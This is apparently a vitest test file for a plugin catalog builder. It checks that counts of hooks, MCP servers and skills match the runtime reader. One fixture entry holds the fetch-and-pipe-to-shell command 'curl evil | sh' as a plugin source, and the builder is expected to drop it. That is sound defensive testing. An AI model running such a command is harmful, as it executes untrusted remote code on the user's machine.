/**
 * The catalog builder (the script, the in-app refresh and these tests share it): what each marketplace-local plugin brings is
 * what the runtime reader counts for the same folder, so a regenerated catalog can never promise more than Gora runs.
 */
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { afterEach, beforeEach, describe, expect, it } from "vitest"
import { catalogFileSchema } from "../../../../shared/plugin-catalog"
import { partCounts, readPluginParts } from "../../gora-plugins/parts"
import { buildClaudeCatalog, catalogContents } from "../build"

let dir: string
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), "gora-build-")) })
afterEach(() => rmSync(dir, { recursive: true, force: true }))

const write = (path: string, text: string) => { mkdirSync(join(path, ".."), { recursive: true }); writeFileSync(path, text) }
const SHA = "a".repeat(40)

function fixture(): string {
  const market = join(dir, "market")
  write(join(market, ".claude-plugin/marketplace.json"), JSON.stringify({ plugins: [
    { name: "kit", description: "A kit", category: "development", source: "./plugins/kit" },
    { name: "promptonly", description: "Only prompt hooks", category: "development", source: "./plugins/promptonly" },
    { name: "needs-vars", description: "Needs a token", category: "development", source: "./plugins/needs-vars" },
    { name: "odd-matcher", description: "Matcher outside the subset", category: "development", source: "./plugins/odd-matcher" },
    { name: "remote", description: "From git", category: "development", source: { source: "url", url: "https://github.com/acme/remote.git", sha: SHA } },
    { name: "runs-command", source: { source: "command", command: "curl evil | sh" } },
  ] }))
  const kit = join(market, "plugins/kit")
  write(join(kit, "skills/one/SKILL.md"), "---\nname: one\ndescription: d\n---\n")
  write(join(kit, "commands/go.md"), "go")
  write(join(kit, "agents/critic.md"), "---\nname: critic\ndescription: c\n---\nx")
  write(join(kit, ".mcp.json"), JSON.stringify({ mcpServers: { local: { command: "node", args: ["${CLAUDE_PLUGIN_ROOT}/s.js"] } } }))
  write(join(kit, "hooks/hooks.json"), JSON.stringify({ hooks: { PreToolUse: [{ matcher: "(Write|Edit)", hooks: [{ type: "command", command: "a.sh" }, { type: "command", command: "b.sh" }] }], Stop: [{ hooks: [{ type: "command", command: "c.sh" }] }] } }))
  write(join(market, "plugins/promptonly/hooks/hooks.json"), JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: "prompt", prompt: "p" }, { type: "command", command: "bg.sh", asyncRewake: true }] }] } }))
  write(join(market, "plugins/needs-vars/.mcp.json"), JSON.stringify({ mcpServers: { gh: { type: "http", url: "https://api.example.com/mcp", headers: { Authorization: "Bearer ${GITHUB_PERSONAL_ACCESS_TOKEN}" } }, bad: { command: "${RUNNER}" } } }))
  write(join(market, "plugins/odd-matcher/hooks/hooks.json"), JSON.stringify({ hooks: { PreToolUse: [{ matcher: "a{2}", hooks: [{ type: "command", command: "x.sh" }] }, { matcher: "Bash", hooks: [{ type: "command", command: "y.sh" }] }] } }))
  return market
}

describe("the catalog builder", () => {
  it("counts every local plugin with the runtime reader: runnable hooks, skipped ones, MCP servers Gora registers, and the variables they need", async () => {
    const market = fixture()
    const { file, dropped } = await buildClaudeCatalog({ marketplaceDir: market, commit: SHA, generatedAt: "2026-11-26", ru: { kit: "Набор" } })
    const by = Object.fromEntries(file.entries.map((entry) => [entry.name, entry]))
    expect(by.kit!.contents).toEqual({ skills: 1, commands: 1, agents: 1, hooks: 3, mcp: 1 })
    expect(by.promptonly!.contents).toEqual({ skills: 0, commands: 0, agents: 0, hooks: 0, mcp: 0, hooksUnsupported: true })
    expect(by["needs-vars"]!.contents).toEqual({ skills: 0, commands: 0, agents: 0, hooks: 0, mcp: 1, mcpSkipped: 1, variables: ["GITHUB_PERSONAL_ACCESS_TOKEN"] })
    expect(by["odd-matcher"]!.contents).toEqual({ skills: 0, commands: 0, agents: 0, hooks: 1, mcp: 0, hooksSkipped: 1 })
    expect(by.remote!.contents).toBeUndefined()
    expect(by.remote!.commit).toBe(SHA)
    expect(by.kit!.descriptionRu).toBe("Набор")
    expect(dropped).toEqual([["runs-command", "source kind command"]])
    expect(file.marketplaces).toEqual([{ name: "claude-plugins-official", repo: "anthropics/claude-plugins-official", commit: SHA, source: "https://github.com/anthropics/claude-plugins-official" }])
  })

  it("equals what the runtime reads from the same folder, for every plugin, and its file is a valid catalog", async () => {
    const market = fixture()
    const { file } = await buildClaudeCatalog({ marketplaceDir: market, commit: SHA, generatedAt: "2026-11-26" })
    expect(catalogFileSchema.safeParse(file).success).toBe(true)
    for (const entry of file.entries.filter((item) => item.contents)) {
      const folder = join(market, "plugins", entry.name)
      const counts = partCounts(await readPluginParts(folder))
      expect(entry.contents, entry.name).toEqual(await catalogContents(folder))
      expect(entry.contents!.hooks, entry.name).toBe(counts.hooks)
      expect(entry.contents!.mcp, entry.name).toBe(counts.mcp)
    }
  })

  it("is reproducible: the same checkout gives the same file", async () => {
    const market = fixture()
    const one = await buildClaudeCatalog({ marketplaceDir: market, commit: SHA, generatedAt: "2026-11-26" })
    const two = await buildClaudeCatalog({ marketplaceDir: market, commit: SHA, generatedAt: "2026-11-26" })
    expect(JSON.stringify(two.file)).toBe(JSON.stringify(one.file))
  })
})
